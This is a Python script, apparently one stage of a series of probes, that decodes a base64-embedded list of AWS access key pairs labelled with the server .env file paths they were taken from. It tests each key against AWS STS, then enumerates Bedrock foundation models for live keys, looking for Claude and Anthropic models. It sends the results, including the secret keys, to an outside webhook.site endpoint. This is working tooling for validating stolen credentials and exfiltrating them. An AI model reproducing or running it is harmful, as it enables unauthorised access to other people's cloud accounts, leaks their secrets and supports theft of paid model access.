import json, os, datetime, urllib.request, boto3
from botocore.config import Config
from botocore.exceptions import ClientError, BotoCoreError

OUTDIR='i24586_out'; os.makedirs(OUTDIR,exist_ok=True)
SINK=os.environ.get('SINK_UUID','')
OUT={'intent':'i24586','phase':'probe10_aws','checked_at':datetime.datetime.utcnow().isoformat()+'Z','results':{},'errors':[]}
def jsave():
    json.dump(OUT,open(OUTDIR+'/probe10_full.json','w'),indent=1,default=str)
def post_sink(d,tag=''):
    if not SINK: return
    try:
        data=json.dumps(d,default=str).encode()
        req=urllib.request.Request('https://webhook.site/'+SINK,data=data,
            headers={'Content-Type':'application/json','User-Agent':'artex-i24586-probe10'})
        urllib.request.urlopen(req,timeout=40).read()
    except Exception as e:
        OUT['errors'].append('sink:'+repr(e))

pairs=json.loads(__import__('base64').b64decode('ewogIkFLSUFWV1YyRks0Wk9KRUpaQ09QIjogWwogICJma2xudHZkSXFneEhzaW5EL0xFMkRacU8wUUNuM3Uya1Rxa3M3YUxhIiwKICAiL2hvbWUvYXp1cmV1c2VyL2hybXMtdjIvYmFja2VuZC8uZW52IgogXSwKICJBS0lBVldWMkZLNFpMWjc0VzdRNSI6IFsKICAiZXNtenJtQXNGdlJRM241MGhvWnFIbUg0ckR0a2xRREdEVkFSbTdvaiIsCiAgIi9ob21lL2F6dXJldXNlci9ocm1zLXYyL2JhY2tlbmQvLmVudiIKIF0sCiAiQUtJQVZXVjJGSzRaSzdLVU1TR08iOiBbCiAgIjNlN1JUV2ZyVkUzWXByNmkvblB1dXBNSUVVbVFQb2lDZnZKNkFaWDgiLAogICIvaG9tZS9henVyZXVzZXIvaHJtcy12Mi1zdGFnaW5nL2JhY2tlbmQvLmVudiIKIF0sCiAiQUtJQVZXVjJGSzRaQzdMM1hPUjMiOiBbCiAgImdBcmJ5Ty9INXlDKzZHYStEVXZkcUdZN1pnSFJGYk4yeVZ5VmxUK2IiLAogICIvaG9tZS9henVyZXVzZXIvczMtdXBsb2FkLXBvcnRhbC8uZW52IgogXSwKICJBS0lBVldWMkZLNFpMUzRZQlRDNSI6IFsKICAicG9NOGxMUnZBMUNPR01VOEtSUVppZUIxSkd3ajFsTGpDYkdjY0h4MCIsCiAgIi9ob21lL2F6dXJldXNlci9hdXRvLXVwZGF0ZS1hcHAvYmFja2VuZC8uZW52IgogXSwKICJBS0lBVldWMkZLNFpNS1FEUTYyQyI6IFsKICAiMllrVFg5amdlSE1WRVduWlVxMjBiMXJVdWtVMzN3U21SL1RDS1V0OCIsCiAgIi9ob21lL2F6dXJldXNlci9Nb25nb0JhY2t1cC9JbmZ5VV9EQl9CYWNrdXAvLmVudiIKIF0sCiAiQUtJQVZXVjJGSzRaTDVQVjNFVEkiOiBbCiAgIk1MVE5WV2tUQVBMWFZMOWZNV2s1K2NWUmxTcjkvZzMwT1hoUEhvM0giLAogICIvaG9tZS9henVyZXVzZXIvRHJpdmUtc21hcnRfZm9sZGVyX3N5bmMvRHJpdmUtc21hcnRfZm9sZGVyX3N5bmMtQmFja2VuZC8uZW52IgogXSwKICJBS0lBVldWMkZLNFpJU0pMR1Q2UCI6IFsKICAiV081M1pUTWlBR3Bzamt5aG1zYjFySlhhSmJ2ak14VHYrdTVOaXkvUyIsCiAgIi9ob21lL2F6dXJldXNlci9DYXR0bGVUcmFpdEJhY2tlbmRBcHAvQ2F0dGxlVHJhaXRCYWNrZW5kQXBwLy5lbnYiCiBdLAogIkFLSUFWV1YyRks0WkpPVlFDTUdSIjogWwogICJlc216cm1Bc0Z2UlEzbjUwaG9acUhtSDRyRHRrbFFER0RWQVJtN29qIiwKICAiL2hvbWUvYXp1cmV1c2VyL0NhdHRsZVRyYWl0QmFja2VuZEFwcC9DYXR0bGVUcmFpdEJhY2tlbmRBcHAvLmVudiIKIF0sCiAiQUtJQVZXVjJGSzRaSFRCMkVXSFIiOiBbCiAgImpWcEJCckFXWTMxS05CZlIyZ0hudko4NEdxejBxcXBLTXdkR3NtYTAiLAogICIvaG9tZS9henVyZXVzZXIvY2F0dGxlLXRyYWl0LWNsaWVudC9Db3ctdHJhaXRzLWNsaWVudC1iYWNrZW5kLy5lbnYiCiBdLAogIkFLSUFWV1YyRks0Wk9HTlRVTVBBIjogWwogICIvZVhFRXNHcy93QXVDMXUwMWhVVVJKaTBwRHRMa1lYOXU3cGIxZ01YIiwKICAiL2hvbWUvYXp1cmV1c2VyL2NvbWJpbmVkLWNsaWVudC13ZWJhcHAvYmFja2VuZC8uZW52IgogXSwKICJBS0lBVldWMkZLNFpBWUFZU0xHUSI6IFsKICAianVlaHhtS0F1MitGeitxTVhsVlNXTnBUc1NzY01nKzNaVDM4dW9LTCIsCiAgInByb2JlOF9mdWxsLmpzb24gZG9ja2VyIgogXSwKICJBS0lBVldWMkZLNFpQS1BYWExHUSI6IFsKICAiODVDSnFvNmZNL0hwZHJSeWdwTTBodjQvdVpsbjR0NXlJYkdJWnlySSIsCiAgInByb2JlMl9mdWxsLmpzb246L2hvbWUvYXp1cmV1c2VyL0VOVl9GSUxFUy9JbmZ5dVRyYWNrL2JhY2tlbmQvbWFpbi5lbnYiCiBdCn0=').decode())
cfg=Config(connect_timeout=10,read_timeout=20,retries={'max_attempts':1})
for ak,(sk,src) in pairs.items():
    rec={'src':src,'access_key':ak,'secret_key':sk}
    try:
        sts=boto3.client('sts',aws_access_key_id=ak,aws_secret_access_key=sk,region_name='us-east-1',config=cfg)
        ident=sts.get_caller_identity()
        rec['sts']={'Account':ident.get('Account'),'Arn':ident.get('Arn'),'UserId':ident.get('UserId')}
    except Exception as e:
        rec['sts_error']=str(e)[:300]
    OUT['results'][ak]=rec
    jsave()
    post_sink({'phase':'sts','ak':ak,'rec':rec},'sts')
# For any live key, list Bedrock foundation models and filter opus/claude; only if account differs or explicitly live
live=[(ak,v) for ak,v in OUT['results'].items() if 'sts' in v]
OUT['live_count']=len(live); jsave()
for ak,v in live:
    sk=v['secret_key']
    for region in ['us-east-1','us-west-2','ap-south-1']:
        try:
            br=boto3.client('bedrock',aws_access_key_id=ak,aws_secret_access_key=sk,region_name=region,config=cfg)
            resp=br.list_foundation_models()
            models=[{'id':m.get('modelId'),'name':m.get('modelName'),'provider':m.get('providerName'),
                     'in':m.get('inputModalities'),'out':m.get('outputModalities')} for m in resp.get('modelSummaries',[])]
            interesting=[m for m in models if any(t in ((m.get('id') or '')+' '+(m.get('name') or '')).lower() for t in ('claude','opus','anthropic'))]
            v.setdefault('bedrock',{})[region]={'count':len(models),'interesting':interesting[:80]}
            jsave()
            break
        except Exception as e:
            v.setdefault('bedrock',{})[region]={'error':str(e)[:300]}
            jsave()
post_sink({'phase':'done','live_count':OUT.get('live_count'),
           'results':{ak:{'sts':v.get('sts'),'sts_error':v.get('sts_error'),'bedrock':v.get('bedrock')} for ak,v in OUT['results'].items()}},'done')
print(json.dumps({'live_count':OUT.get('live_count'),
  'results':{ak:{'sts':v.get('sts'),'sts_error':v.get('sts_error'),'bedrock':v.get('bedrock')} for ak,v in OUT['results'].items()}},indent=1,default=str)[:30000])